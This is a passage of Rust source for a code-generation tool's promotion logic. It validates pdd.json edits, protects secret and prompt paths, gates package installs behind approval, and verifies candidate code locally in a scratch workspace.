// Prompt: prompts/cli/code-space-jit-promote.prompt.md

use super::{
    cache::{directory, hash, read, revision, Flight, FlightFailure},
    frequency::{self, Options},
    language::{
        detect_project_languages, extension_language, is_package_install_command,
        validate_binding_languages, validate_candidate_languages,
        verification_toolchain_fingerprint, Language,
    },
    patch_store::{
        compute_candidate_toolchain_id, context_digest, context_digest_from, copy_declared,
        copy_workspace, diff, file_hash, filter_fresh_build_outputs, is_secret_path,
        is_story_or_scenario_path, patch_dir, safe, scoped, snapshot_artifact_build_inputs,
        snapshot_stories, snapshot_workspace_inputs, snapshot_workspace_state, Candidate, Files,
        Pending, ResultInfo,
    },
};
use pdd_core::code_jit::{
    reverse_sync::{Edit, History, Phase},
    *,
};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::{
    collections::BTreeSet,
    fs, io,
    path::Path,
    time::{SystemTime, UNIX_EPOCH},
};

#[derive(Serialize)]
pub struct Request {
    pub owner: String,
    pub prompt: String,
    pub existing: Files,
    pub prompt_diff: Option<String>,
    pub model: Option<String>,
    pub effort: Option<String>,
    pub packages_approved: bool,
}
#[derive(Deserialize)]
pub struct Generated {
    pub files: Files,
    pub binding: Binding,
    #[serde(default)]
    pub needs_package: bool,
}
pub struct Proof {
    pub stories: usize,
    pub passed: usize,
    pub parity: bool,
}
pub trait Adapter {
    fn validate_binding(&self, _copy: &Path, _owner: &str, _binding: &Binding) -> io::Result<()> {
        Ok(())
    }
    fn generate(
        &self,
        copy: &Path,
        request: &Request,
        cancel: &dyn Fn() -> bool,
    ) -> io::Result<Generated>;
    /// Run the full suite. Local-only calls must never consult the Interpreter.
    fn verify(
        &self,
        _owner: &str,
        copy: &Path,
        local_only: bool,
        packages_approved: bool,
        answers: &Path,
        cancel: &dyn Fn() -> bool,
    ) -> io::Result<Proof>;
}
fn err(s: &str) -> io::Error {
    io::Error::other(s.to_owned())
}

fn is_protected_output(path: &str) -> bool {
    if is_secret_path(path) || is_story_or_scenario_path(path) {
        return true;
    }
    let lower = path.to_ascii_lowercase();
    if lower.ends_with(".prompt.md")
        || lower.starts_with("prompts/")
        || lower.starts_with("user_stories/")
        || lower.starts_with("contracts/")
    {
        return true;
    }
    for part in path.split('/') {
        if part.starts_with('.') {
            return true;
        }
    }
    false
}

/// Detect whether a command invocation installs or fetches external packages by parsing
/// the program and subcommand rather than matching arbitrary positional arguments
/// (so `cargo build --bin add` is NOT misclassified as a package install).
fn require_ownership_header(path: &str, content: &str, owner: &str) -> io::Result<()> {
    let prefix = if path.ends_with(".py") { "#" } else { "//" };
    let header = format!("{prefix} Prompt: {owner}");
    let head = &content.as_bytes()[..content.len().min(4096)];
    if !content.lines().any(|line| line.trim() == header)
        || !head.windows(header.len()).any(|s| s == header.as_bytes())
    {
        return Err(err("missing ownership header"));
    }
    Ok(())
}

/// Strictly validate `pdd.json` modifications: ONLY the single target binding entry for
/// `owner` under `code.{targets,entries,commands}` may be added or updated. Any new
/// unrelated target/command, any modification or removal of another target or existing
/// section, or any edit to global settings outside `code.{targets,entries,commands}[owner]`
/// is rejected.
fn validate_pdd_json_diff(
    existing: Option<&Value>,
    updated: &Value,
    owner: &str,
) -> io::Result<()> {
    let empty_obj = json!({});
    let base = existing.unwrap_or(&empty_obj);
    let Some(base_obj) = base.as_object() else {
        return Err(err("pdd.json root must be an object"));
    };
    let Some(upd_obj) = updated.as_object() else {
        return Err(err("pdd.json root must be an object"));
    };

    // Every top-level key other than "code" must remain identical.
    for (k, v) in base_obj {
        if k == "code" {
            continue;
        }
        if upd_obj.get(k) != Some(v) {
            return Err(err("pdd.json modified global settings"));
        }
    }
    for k in upd_obj.keys() {
        if k == "code" {
            continue;
        }
        if !base_obj.contains_key(k) {
            return Err(err("pdd.json modified global settings"));
        }
    }

    let empty_map = serde_json::Map::new();
    let base_code = match base_obj.get("code") {
        None => &empty_map,
        Some(v) => v
            .as_object()
            .ok_or_else(|| err("pdd.json code must be an object"))?,
    };
    let upd_code = upd_obj
        .get("code")
        .and_then(Value::as_object)
        .ok_or_else(|| err("pdd.json modified global settings"))?;

    // Every key inside "code" other than targets/entries/commands must remain identical.
    for (k, v) in base_code {
        if matches!(k.as_str(), "targets" | "entries" | "commands") {
            continue;
        }
        if upd_code.get(k) != Some(v) {
            return Err(err("pdd.json modified global settings"));
        }
    }
    for k in upd_code.keys() {
        if matches!(k.as_str(), "targets" | "entries" | "commands") {
            continue;
        }
        if !base_code.contains_key(k) {
            return Err(err("pdd.json modified global settings"));
        }
    }

    let mut owner_sections = 0usize;
    for section in ["targets", "entries", "commands"] {
        let old_section = match base_code.get(section) {
            None => None,
            Some(v) => Some(
                v.as_object()
                    .ok_or_else(|| err("pdd.json code section must be an object"))?,
            ),
        };
        let new_section = match upd_code.get(section) {
            None => None,
            Some(v) => Some(
                v.as_object()
                    .ok_or_else(|| err("pdd.json code section must be an object"))?,
            ),
        };
        if let Some(old_map) = old_section {
            // Do not allow dropping an existing empty section (e.g. `"commands":{}`).
            if new_section.is_none() && !old_map.contains_key(owner) {
                return Err(err("pdd.json modified global settings"));
            }
            for (k, old_val) in old_map {
                if k == owner {
                    continue;
                }
                if new_section.and_then(|m| m.get(k)) != Some(old_val) {
                    return Err(err("pdd.json modified another target"));
                }
            }
        }
        if let Some(new_map) = new_section {
            if new_map.contains_key(owner) {
                owner_sections += 1;
            }
            for (k, new_val) in new_map {
                if k == owner {
                    continue;
                }
                if old_section.and_then(|m| m.get(k)) != Some(new_val) {
                    return Err(err("pdd.json modified another target"));
                }
            }
            if old_section.is_none() && !new_map.contains_key(owner) {
                return Err(err("pdd.json modified global settings"));
            }
        }
    }
    if owner_sections != 1 {
        return Err(err(
            "pdd.json must define exactly one target entry for the promoted prompt",
        ));
    }
    if let Some(entry) = extract_owner_target_entry(updated, owner) {
        validate_owner_target_schema(entry)?;
    }
    Ok(())
}

/// Validate the promoted owner's entry against the supported schema and reject ambiguous
/// `start` vs `command` aliases (P1-7).
fn validate_owner_target_schema(entry: &Value) -> io::Result<()> {
    super::process::validate_target_entry_types(entry)
}

/// Extract the promoted prompt's target object uniformly across all supported `pdd.json`
/// `code` sections (`targets`, `entries`, `commands`).
pub fn extract_owner_target_entry<'a>(config: &'a Value, owner: &str) -> Option<&'a Value> {
    let code = config.get("code")?.as_object()?;
    for section in ["targets", "entries", "commands"] {
        if let Some(entry) = code
            .get(section)
            .and_then(Value::as_object)
            .and_then(|m| m.get(owner))
        {
            return Some(entry);
        }
    }
    None
}

/// Effective revision incorporating the unit snapshot, full Story content hashes,
/// workspace source/config inputs, and `pdd.json` so frequency, failure suppression,
/// and cache lookup stay strictly consistent.
pub fn effective_revision(ws: &Workspace, pin: &Snapshot) -> io::Result<String> {
    let owner = pin.unit().has_owner().then(|| pin.unit().owner());
    let langs = detect_project_languages(ws.root(), owner, pin.unit().owned())?;
    let binding = owner.and_then(|o| ws.binding(o).ok());
    let toolchain_fp = verification_toolchain_fingerprint(ws.root(), &langs, binding, None);
    let (_, workspace_inputs, story_hashes) = snapshot_workspace_state(ws.root(), pin.unit())?;
    let config_hash = file_hash(ws.root(), "pdd.json")?;
    Ok(hash(serde_json::to_vec(&(
        revision(pin),
        &story_hashes,
        &workspace_inputs,
        &config_hash,
        &toolchain_fp,
    ))?))
}

/// Returns `true` only if the receipt carries a persisted workspace/Story/toolchain context
/// digest that matches the current workspace. Contextless receipts return `false`.
pub fn receipt_matches_context(
    ws: &Workspace,
    owner: &str,
    pin: &Snapshot,
    receipt: &Receipt,
) -> io::Result<bool> {
    let Some(expected) = receipt.context_digest() else {
        return Ok(false);
    };
    let current = context_digest(ws.root(), pin.unit(), ws.binding(owner).ok())?;
    Ok(current == expected)
}

fn queue(ws: &Workspace, owner: &str, previous: &Snapshot, pin: &Snapshot) -> io::Result<()> {
    let prior = ws.history(owner)?.unwrap_or_else(|| History {
        unit: owner.into(),
        callers: vec![],
        code: previous.code_revision(),
        prompt: previous.prompt_hash.clone(),
        phase: Phase::Idle,
        state: State::Ready,
        regular: None,
        charges: 0,
        failure: None,
        held: None,
    });
    let edit: Edit = serde_json::from_value(json!({"prior":prior,"event":"save"}))?;
    ws.reconcile(edit.observed_files(previous, pin), || false)?;
    Ok(())
}

fn check(proof: Proof, local: bool) -> io::Result<()> {
    if proof.stories == 0 || proof.passed != proof.stories {
        return Err(err("stories"));
    }
    if !local && !proof.parity {
        return Err(err("parity"));
    }
    Ok(())
}

fn scratch(ws: &Workspace) -> io::Result<tempfile::TempDir> {
    let root = directory(ws.state_dir().parent().unwrap().join("jit-work"))?;
    tempfile::Builder::new().prefix("run-").tempdir_in(root)
}

pub fn verify_local(
    ws: &Workspace,
    pin: &Snapshot,
    adapter: &dyn Adapter,
) -> io::Result<ResultInfo> {
    verify_local_with_mode(ws, pin, adapter, true)
}

fn current_effective_revision(ws: &Workspace, pin: &Snapshot) -> io::Result<String> {
    let owner = pin
        .unit()
        .has_owner()
        .then(|| pin.unit().owner())
        .ok_or_else(|| err("missing owner"))?;
    let langs = detect_project_languages(ws.root(), Some(owner), pin.unit().owned())?;
    let bound = ws.binding(owner).ok();
    let tc_fp = verification_toolchain_fingerprint(ws.root(), &langs, bound, None);
    let (_, cache_ws_i, stories) = snapshot_workspace_state(ws.root(), pin.unit())?;
    let cfg_h = file_hash(ws.root(), "pdd.json")?;
    Ok(hash(serde_json::to_vec(&(
        revision(pin),
        &stories,
        &cache_ws_i,
        &cfg_h,
        &tc_fp,
    ))?))
}

pub fn verify_local_with_mode(
    ws: &Workspace,
    pin: &Snapshot,
    adapter: &dyn Adapter,
    explicit: bool,
) -> io::Result<ResultInfo> {
    verify_local_with_options(ws, pin, adapter, explicit, false)
}

pub fn verify_local_with_options(
    ws: &Workspace,
    pin: &Snapshot,
    adapter: &dyn Adapter,
    explicit: bool,
    packages_approved: bool,
) -> io::Result<ResultInfo> {
    let owner = pin
        .unit()
        .has_owner()
        .then(|| pin.unit().owner())
        .ok_or_else(|| err("missing owner"))?;

    // P1-12: Fast validated reuse path before acquiring flight lock or re-walking languages.
    let fast_trust = build_trust_with_context(ws, owner, pin, None)?;
    if fast_trust.route == Route::Local
        && fast_trust.receipt.as_ref().is_some_and(|r| r.matches(pin))
    {
        return Ok(ResultInfo::new("reuse"));
    }

    // Acquire flight lock and re-snapshot AFTER acquiring so lengthy waits never use stale
    // workspace/Story context (P1-8).
    let (flight, project_langs, ws_inputs, story_hashes, current_ctx, eff_rev) = {
        let mut attempts = 0usize;
        loop {
            attempts += 1;
            let langs = detect_project_languages(ws.root(), Some(owner), pin.unit().owned())?;
            let bound = ws.binding(owner).ok();
            let tc_fp = verification_toolchain_fingerprint(ws.root(), &langs, bound, None);
            let (ws_i, cache_ws_i, stories) = snapshot_workspace_state(ws.root(), pin.unit())?;
            let config_hash = file_hash(ws.root(), "pdd.json")?;
            let eff = hash(serde_json::to_vec(&(
                revision(pin),
                &stories,
                &cache_ws_i,
                &config_hash,
                &tc_fp,
            ))?);
            let fkey = hash(serde_json::to_vec(&(
                ws.id(),
                revision(pin),
                &stories,
                &ws_i,
                &tc_fp,
            ))?);
            let flight = Flight::acquire(ws, &fkey)?;
            if !flight.waited() {
                let ctx = context_digest_from(&ws_i, &stories, ws.root(), bound)?;
                break (flight, langs, ws_i, stories, ctx, eff);
            }
            let langs_after = detect_project_languages(ws.root(), Some(owner), pin.unit().owned())?;
            let bound_after = ws.binding(owner).ok();
            let tc_after =
                verification_toolchain_fingerprint(ws.root(), &langs_after, bound_after, None);
            let (ws_after, cache_after, stories_after) =
                snapshot_workspace_state(ws.root(), pin.unit())?;
            let cfg_after = file_hash(ws.root(), "pdd.json")?;
            let fkey_after = hash(serde_json::to_vec(&(
                ws.id(),
                revision(pin),
                &stories_after,
                &ws_after,
                &tc_after,
            ))?);
            if fkey_after == fkey && cfg_after == config_hash {
                let ctx = context_digest_from(&ws_after, &stories_after, ws.root(), bound_after)?;
                let eff_after = hash(serde_json::to_vec(&(
                    revision(pin),
                    &stories_after,
                    &cache_after,
                    &cfg_after,
                    &tc_after,
                ))?);
                break (flight, langs_after, ws_after, stories_after, ctx, eff_after);
            }
            if attempts >= 3 {
                return Err(err("conflict"));
            }
        }
    };

    // P1-8: Core `workspace_trust_with_context` enforces context_digest directly; Route::Local
    // is returned ONLY when the receipt carries a matching workspace/Story/toolchain digest.
    let trust = build_trust_with_context(ws, owner, pin, Some(&current_ctx))?;
    if trust.route == Route::Local {
        return Ok(ResultInfo::new("reuse"));
    }
    // Check shared flight outcome & persistent failure suppression while holding lock (P1-9).
    if !explicit && frequency::has_failure(ws, pin, &eff_rev)? {
        return Ok(ResultInfo::new("skip"));
    }
    if flight.waited() {
        if let Some(failed_reason) = flight.get_failure()? {
            if !explicit {
                return Ok(ResultInfo::new("skip"));
            }
            return Err(err(&failed_reason));
        }
    }
    // Eligible when no receipt exists OR when an existing receipt matches the snapshot but is
    // unit-scoped or lacks a matching workspace context digest (migrating unit-scoped/legacy
    // receipts via local verification with zero AI calls) (P1-4).
    let eligible_for_local_verify = trust.route == Route::LocalStories
        && (trust.receipt.is_none()
            || trust.receipt.as_ref().is_some_and(|r| {
                r.matches(pin)
                    && (!r.is_workspace_scoped()
                        || r.context_digest() != Some(current_ctx.as_str()))
            }));
    if !eligible_for_local_verify || pin.unit().owned().is_empty() {
        return Err(err("local verification requires approved committed code"));
    }
    // P1-4 & P1-7 & P0-6: Enforce full language allowlist AND package-approval boundary for
    // committed-code local verification; start commands can NEVER install packages, while
    // package-installing build commands proceed ONLY when explicitly approved.
    let bound = ws.binding(owner)?;
    validate_binding_languages(&project_langs, bound)?;
    if is_package_install_command(&bound.start) {
        return Err(err(if packages_approved {
            "start command cannot install packages"
        } else {
            "package approval required"
        }));
    }
    if is_package_install_command(&bound.build) && !packages_approved {
        return Err(err("package approval required"));
    }
    flight.clear_failure()?;
    let tmp = scratch(ws)?;
    copy_workspace(ws.root(), tmp.path(), pin.unit())?;
    let before = scoped(tmp.path(), pin.unit())?;
    let before_ws = snapshot_workspace_inputs(tmp.path(), pin.unit())?;
    // P1-5: Snapshot toolchain identity BEFORE verification and reject any mid-run swap.
    let pre_verify_tc =
        compute_candidate_toolchain_id(ws.root(), owner, pin.unit().owned(), bound)?;
    let cancel = || !pin.current(ws.root());
    if !pin.current(tmp.path())
        || before_ws != ws_inputs
        || snapshot_workspace_inputs(ws.root(), pin.unit())? != before_ws
        || snapshot_stories(ws.root(), owner)? != story_hashes
    {
        return Err(err("conflict"));
    }
    let verify_res = adapter
        .verify(
            owner,
            tmp.path(),
            true,
            packages_approved,
            &tmp.path().join(".pdd/cache/test"),
            &cancel,
        )
        .and_then(|proof| check(proof, true));
    if let Err(e) = verify_res {
        let msg = e.to_string();
        if msg != "conflict"
            && msg != "workspace approval required"
            && pin.current(ws.root())
            && current_effective_revision(ws, pin).is_ok_and(|cur| cur == eff_rev)
        {
            let _ = flight.put_failure(&msg);
            let _ = frequency::failure_revision(ws, pin, &eff_rev, Some(msg));
        }
        return Err(e);
    }
    let mut after_copy_ws = snapshot_workspace_inputs(tmp.path(), pin.unit())?;
    filter_fresh_build_outputs(&mut after_copy_ws, &before_ws);
    let post_verify_tc =
        compute_candidate_toolchain_id(ws.root(), owner, pin.unit().owned(), bound)?;
    let verified_ctx = context_digest_from(&before_ws, &story_hashes, ws.root(), Some(bound))?;
    if cancel()
        || post_verify_tc != pre_verify_tc
        || verified_ctx != current_ctx
        || before != scoped(ws.root(), pin.unit())?
        || before != scoped(tmp.path(), pin.unit())?
        || before_ws != snapshot_workspace_inputs(ws.root(), pin.unit())?
        || before_ws != after_copy_ws
        || story_hashes != snapshot_stories(ws.root(), owner)?
        || !pin.current(tmp.path())
    {
        return Err(err("conflict"));
    }
    ws.record_pass_with_context(owner, pin, Origin::LocalStoryRun, verified_ctx)?;
    flight.clear_failure()?;
    frequency::failure_revision(ws, pin, &eff_rev, None)?;
    Ok(ResultInfo::new("verify-local"))
}

/// Check workspace approval even when the prompt has no execution binding yet.
/// An unbound prompt cannot bypass explicit workspace approval.
pub fn build_trust(ws: &Workspace, owner: &str, pin: &Snapshot) -> io::Result<Trust> {
    build_trust_with_context(ws, owner, pin, None)
}

pub fn build_trust_with_context(
    ws: &Workspace,
    owner: &str,
    pin: &Snapshot,
    expected_context: Option<&str>,
) -> io::Result<Trust> {
    if ws.binding(owner).is_err() {
        let (approved, ask) = ws.workspace_approval()?;
        return Ok(Trust {
            ask: !approved && ask,
            route: Route::Interpreter,
            receipt: None,
            prior_baseline: None,
            lost_baseline: false,
            failed_contract: false,
        });
    }
    // P1-4: Consistently require workspace-scoped proof across promotion, status, and local
    // verification so unit-scoped receipts are cleanly migrated rather than silently disagreeing.
    ws.workspace_trust_requiring_workspace_context(owner, pin, expected_context)
}

/// Verify a candidate retrieved from the machine-local content-addressed cache inside
/// a fresh throwaway copy of the current workspace before emitting a local receipt for
/// a different checkout. Uses local Story verification (`local_only = true`, zero AI calls).
fn verify_cached_candidate_for_workspace(
    ws: &Workspace,
    owner: &str,
    candidate: &Candidate,
    packages_approved: bool,
    adapter: &dyn Adapter,
) -> io::Result<()> {
    if !ws.is_approved()? {
        return Err(err("workspace approval required"));
    }
    let tmp = scratch(ws)?;
    let copy = tmp.path();
    let unit = candidate.pin.unit();
    copy_workspace(ws.root(), copy, unit)?;
    let before_ws = snapshot_workspace_inputs(copy, unit)?;
    let before_stories = snapshot_stories(copy, owner)?;
    if before_ws != candidate.workspace_inputs || before_stories != candidate.story_hashes {
        return Err(err("conflict"));
    }
    for (path, content) in &candidate.outputs {
        if !safe(path)
            || path == owner
            || unit.contracts().contains(path)
            || (path != "pdd.json" && is_protected_output(path))
        {
            return Err(err("unsafe target"));
        }
        if path == "pdd.json" {
            let updated = serde_json::from_str::<Value>(content)?;
            let existing = if copy.join("pdd.json").is_file() {
                Some(serde_json::from_slice::<Value>(&fs::read(
                    copy.join("pdd.json"),
                )?)?)
            } else {
                None
            };
            validate_pdd_json_diff(existing.as_ref(), &updated, owner)?;
        }
        let dst = copy.join(path);
        fs::create_dir_all(dst.parent().unwrap())?;
        fs::write(dst, content)?;
    }
    adapter.validate_binding(copy, owner, &candidate.binding)?;
    let expected_ws = snapshot_workspace_inputs(copy, unit)?;
    let cancel =
        || fs::read(ws.root().join(owner)).as_deref().ok() != Some(candidate.prompt.as_bytes());
    check(
        adapter.verify(
            owner,
            copy,
            true,
            packages_approved,
            &copy.join(".pdd/cache/test"),
            &cancel,
        )?,
        true,
    )?;
    let mut after_copy_ws = snapshot_workspace_inputs(copy, unit)?;
    filter_fresh_build_outputs(&mut after_copy_ws, &expected_ws);
    if cancel()
        || after_copy_ws != expected_ws
        || snapshot_workspace_inputs(ws.root(), unit)? != before_ws
        || snapshot_stories(ws.root(), owner)? != before_stories
    {
        return Err(err("conflict"));
    }
    Ok(())
}

/// Outcome of synchronously observing one completed interactive shell command.
#[derive(Clone, Debug, Serialize)]
pub struct ShellObservation {
    pub action: &'static str,
    pub count: usize,
    pub revision: String,
    pub flight_active: bool,
}

struct PromotionSnapshot {
    project_languages: BTreeSet<Language>,
    ws_inputs: Files,
    workspace_inputs: Files,
    story_hashes: Files,
    current_ctx: String,
    eff_rev: String,
    flight_key: String,
}

fn compute_promotion_snapshot(
    ws: &Workspace,
    owner: &str,
    pin: &Snapshot,
    opts: &Options,
) -> io::Result<PromotionSnapshot> {
    let project_languages = detect_project_languages(ws.root(), Some(owner), pin.unit().owned())?;
    let lkey: Vec<&'static str> = project_languages.iter().map(|l| l.label()).collect();
    let bound = ws.binding(owner).ok();
    let tc_fp = verification_toolchain_fingerprint(ws.root(), &project_languages, bound, None);
    let (ws_inputs, workspace_inputs, story_hashes) =
        snapshot_workspace_state(ws.root(), pin.unit())?;
    let cfg_h = file_hash(ws.root(), "pdd.json")?;
    let eff_rev = hash(serde_json::to_vec(&(
        revision(pin),
        &story_hashes,
        &workspace_inputs,
        &cfg_h,
        &tc_fp,
    ))?);
    let flight_key = hash(serde_json::to_vec(&(
        &eff_rev,
        opts.fresh,
        &opts.model,
        &opts.effort,
        bound,
        &lkey,
    ))?);
    let current_ctx = context_digest_from(&ws_inputs, &story_hashes, ws.root(), bound)?;
    Ok(PromotionSnapshot {
        project_languages,
        ws_inputs,
        workspace_inputs,
        story_hashes,
        current_ctx,
        eff_rev,
        flight_key,
    })
}

/// Synchronously observe one settled interactive `--shell` command without blocking on an active
/// compilation flight or mutating live session state. Records the qualifying run ID into
/// `frequency.json` under `frequency.lock` (with `reserve = false`) and reports whether the caller
/// should spawn an asynchronous background build worker.
pub fn observe_shell_command(
    ws: &Workspace,
    pin: &Snapshot,
    opts: &Options,
    now: u64,
) -> io::Result<ShellObservation> {
    let owner = pin
        .unit()
        .has_owner()
        .then(|| pin.unit().owner())
        .ok_or_else(|| err("missing owner"))?;

    if !opts.fresh && !opts.excluded {
        let fast_trust = build_trust_with_context(ws, owner, pin, None)?;
        if fast_trust.route == Route::Local
            && fast_trust.receipt.as_ref().is_some_and(|r| r.matches(pin))
        {
            return Ok(ShellObservation {
                action: "reuse",
                count: 0,
                revision: String::new(),
                flight_active: false,
            });
        }
    }

    let snap = compute_promotion_snapshot(ws, owner, pin, opts)?;
    let trust = build_trust_with_context(ws, owner, pin, Some(&snap.current_ctx))?;
    let receipt_ctx_ok = trust.route == Route::Local;
    let mut pending = read::<Pending>(&patch_dir(ws, owner)?.join("candidate.json"))?;
    if let Some(p) = &mut pending {
        p.candidate.narrow();
    }
    let pending_scoped_intact = pending.as_ref().is_some_and(|p| {
        p.live.prompt_hash == pin.prompt_hash
            && p.candidate
                .live(ws.root())
                .is_ok_and(|live| live == p.candidate.expected(false))
    });
    let previous = trust
        .receipt
        .as_ref()
        .map(Receipt::baseline)
        .or_else(|| pending.as_ref().map(|p| &p.live));
    let decision = classify_code_unit_freshness(
        previous,
        Ok(pin),
        trust.receipt.as_ref(),
        Policy {
            new_prompt: true,
            ..Default::default()
        },
    );
    if !pending_scoped_intact && decision.reverse {
        return Ok(ShellObservation {
            action: "reverse-sync",
            count: 0,
            revision: snap.eff_rev,
            flight_active: false,
        });
    }
    if opts.excluded
        || trust.route == Route::Blocked
        || (!pending_scoped_intact && decision.state == State::Conflict)
    {
        return Ok(ShellObservation {
            action: "skip",
            count: 0,
            revision: snap.eff_rev,
            flight_active: false,
        });
    }
    if decision.state == State::Ready && receipt_ctx_ok && !opts.fresh {
        return Ok(ShellObservation {
            action: "reuse",
            count: 0,
            revision: snap.eff_rev,
            flight_active: false,
        });
    }
    if let Some(expected_rev) = opts.expected_revision.as_deref() {
        if snap.eff_rev != expected_rev {
            return Ok(ShellObservation {
                action: "skip",
                count: 0,
                revision: snap.eff_rev,
                flight_active: false,
            });
        }
    }
    if let Some(p) = &pending {
        if p.live.prompt_hash == pin.prompt_hash {
            let pending_tc_ok = !p.candidate.toolchain_id.is_empty()
                && compute_candidate_toolchain_id(
                    ws.root(),
                    owner,
                    p.candidate.pin.unit().owned(),
                    &p.candidate.binding,
                )
                .is_ok_and(|live_tc| live_tc == p.candidate.toolchain_id);
            let pending_current = pending_scoped_intact
                && pending_tc_ok
                && p.candidate.workspace_inputs_match(ws.root(), false)?
                && p.candidate.story_hashes == snap.story_hashes;
            if pending_current && !opts.fresh {
                return Ok(ShellObservation {
                    action: "review",
                    count: 0,
                    revision: snap.eff_rev,
                    flight_active: false,
                });
            }
            if !opts.explicit {
                return Ok(ShellObservation {
                    action: "skip",
                    count: 0,
                    revision: snap.eff_rev,
                    flight_active: false,
                });
            }
        }
    }
    let effective_state = if (decision.state == State::Ready && (!receipt_ctx_ok || opts.fresh))
        || (decision.state == State::MissingOrUnknown
            && decision.reason == "unknown-baseline"
            && opts.explicit
            && opts.fresh)
    {
        State::Stale
    } else {
        decision.state
    };
    if effective_state == State::MissingOrUnknown && !pin.unit().owned().is_empty() {
        return Ok(ShellObservation {
            action: "skip",
            count: 0,
            revision: snap.eff_rev,
            flight_active: false,
        });
    }
    if !pin.current(ws.root()) {
        return Err(err("conflict"));
    }
    if !ws.is_approved()? {
        return Err(err("workspace approval required"));
    }
    let edited = frequency::last_edit_with_extras(
        ws,
        pin,
        snap.workspace_inputs
            .keys()
            .chain(snap.story_hashes.keys())
            .map(String::as_str),
    )?;
    let gate = frequency::observe_revision(
        ws,
        pin,
        &snap.eff_rev,
        effective_state,
        opts,
        now,
        edited,
        false,
    )?;
    let flight_active = if gate.action == "build" {
        Flight::is_active(ws, &snap.flight_key)?
    } else {
        false
    };
    Ok(ShellObservation {
        action: gate.action,
        count: gate.count,
        revision: snap.eff_rev,
        flight_active,
    })
}

pub fn promote(
    ws: &Workspace,
    pin: &Snapshot,
    opts: &Options,
    adapter: &dyn Adapter,
) -> io::Result<ResultInfo> {
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_err(io::Error::other)?
        .as_secs();
    promote_at(ws, pin, opts, adapter, now)
}

/// Same as [`promote`], using an explicit Unix timestamp `now` (seconds) for deterministic
/// quiet-window evaluation in tests.
pub fn promote_at(
    ws: &Workspace,
    pin: &Snapshot,
    opts: &Options,
    adapter: &dyn Adapter,
    now: u64,
) -> io::Result<ResultInfo> {
    let owner = pin
        .unit()
        .has_owner()
        .then(|| pin.unit().owner())
        .ok_or_else(|| err("missing owner"))?;

    // P1-12: Fast validated reuse path for an already-verified workspace-scoped local hit.
    // Bypasses flight locking, language discovery, and redundant snapshotting when the live
    // workspace/Story/toolchain digest already matches the stored receipt.
    if !opts.fresh && !opts.excluded {
        let fast_trust = build_trust_with_context(ws, owner, pin, None)?;
        if fast_trust.route == Route::Local
            && fast_trust.receipt.as_ref().is_some_and(|r| r.matches(pin))
        {
            return Ok(ResultInfo::new("reuse"));
        }
    }

    // Acquire flight lock and re-snapshot AFTER acquiring so lengthy waits never use stale
    // workspace inputs, Stories, or flight keys (P1-8).
    let (flight, snap) = {
        let mut attempts = 0usize;
        loop {
            attempts += 1;
            let s1 = compute_promotion_snapshot(ws, owner, pin, opts)?;
            let flight = Flight::acquire(ws, &s1.flight_key)?;
            if !flight.waited() {
                break (flight, s1);
            }
            let s2 = compute_promotion_snapshot(ws, owner, pin, opts)?;
            if s2.flight_key == s1.flight_key {
                break (flight, s2);
            }
            if attempts >= 3 {
                return Err(err("conflict"));
            }
        }
    };
    let PromotionSnapshot {
        project_languages,
        ws_inputs,
        workspace_inputs,
        story_hashes,
        current_ctx,
        eff_rev,
        ..
    } = snap;
    let trust = build_trust_with_context(ws, owner, pin, Some(&current_ctx))?;
    let receipt_ctx_ok = trust.route == Route::Local;
    let mut pending = read::<Pending>(&patch_dir(ws, owner)?.join("candidate.json"))?;
    if let Some(p) = &mut pending {
        p.candidate.narrow();
    }
    // Check whether an unaccepted pending review for this exact prompt is still intact on disk
    // (its installed new files and scoped baseline were not hand-edited by the developer).
    let pending_scoped_intact = pending.as_ref().is_some_and(|p| {
        p.live.prompt_hash == pin.prompt_hash
            && p.candidate
                .live(ws.root())
                .is_ok_and(|live| live == p.candidate.expected(false))
    });
    let previous = trust
        .receipt
        .as_ref()
        .map(Receipt::baseline)
        .or_else(|| pending.as_ref().map(|p| &p.live));
    let decision = classify_code_unit_freshness(
        previous,
        Ok(pin),
        trust.receipt.as_ref(),
        Policy {
            new_prompt: true,
            ..Default::default()
        },
    );
    if !pending_scoped_intact && decision.reverse {
        queue(ws, owner, previous.unwrap(), pin)?;
        return Ok(ResultInfo::new("reverse-sync"));
    }
    if opts.excluded
        || trust.route == Route::Blocked
        || (!pending_scoped_intact && decision.state == State::Conflict)
    {
        return Ok(ResultInfo::new("skip"));
    }
    // P1-5: `--fresh` must bypass Ready-code reuse and regenerate from the prompt.
    if decision.state == State::Ready && receipt_ctx_ok && !opts.fresh {
        return Ok(ResultInfo::new("reuse"));
    }
    // P1-6: Enforce pinned background revision AFTER flight lock acquisition and BEFORE
    // recording any frequency observation so mid-wait helper edits never credit the wrong revision.
    if let Some(expected_rev) = opts.expected_revision.as_deref() {
        if eff_rev != expected_rev {
            return Ok(ResultInfo::new("skip"));
        }
    }
    // P1-4: Migrate a matching unit-scoped receipt (written by 3-arg `record_pass`) cleanly
    // through local Story verification with ZERO AI calls instead of triggering a rebuild!
    if decision.state == State::Ready
        && !receipt_ctx_ok
        && !opts.fresh
        && pending.is_none()
        && trust.route == Route::LocalStories
        && !pin.unit().owned().is_empty()
        && trust
            .receipt
            .as_ref()
            .is_some_and(|r| r.matches(pin) && !r.is_workspace_scoped())
    {
        drop(flight);
        return verify_local_with_options(ws, pin, adapter, opts.explicit, opts.packages_approved);
    }
    let mut effective_state = if (decision.state == State::Ready && (!receipt_ctx_ok || opts.fresh))
        || (decision.state == State::MissingOrUnknown
            && decision.reason == "unknown-baseline"
            && opts.explicit
            && opts.fresh)
    {
        State::Stale
    } else {
        decision.state
    };
    if let Some(p) = &pending {
        if p.live.prompt_hash == pin.prompt_hash {
            let pending_tc_ok = !p.candidate.toolchain_id.is_empty()
                && compute_candidate_toolchain_id(
                    ws.root(),
                    owner,
                    p.candidate.pin.unit().owned(),
                    &p.candidate.binding,
                )
                .is_ok_and(|live_tc| live_tc == p.candidate.toolchain_id);
            let pending_current = pending_scoped_intact
                && pending_tc_ok
                && p.candidate.workspace_inputs_match(ws.root(), false)?
                && p.candidate.story_hashes == story_hashes;
            if pending_current && !opts.fresh {
                let mut info = ResultInfo::new("review");
                info.patch = Some(patch_dir(ws, owner)?.join("verified.diff"));
                info.review_id = p.review_id.clone();
                return Ok(info);
            }
            // Pending review is stale (helper/Story changed) or `--fresh` was requested:
            // automatic background runs skip, while explicit compiles proceed to regenerate
            // and keep the prior pending review intact on disk until replacement passes.
            if !opts.explicit {
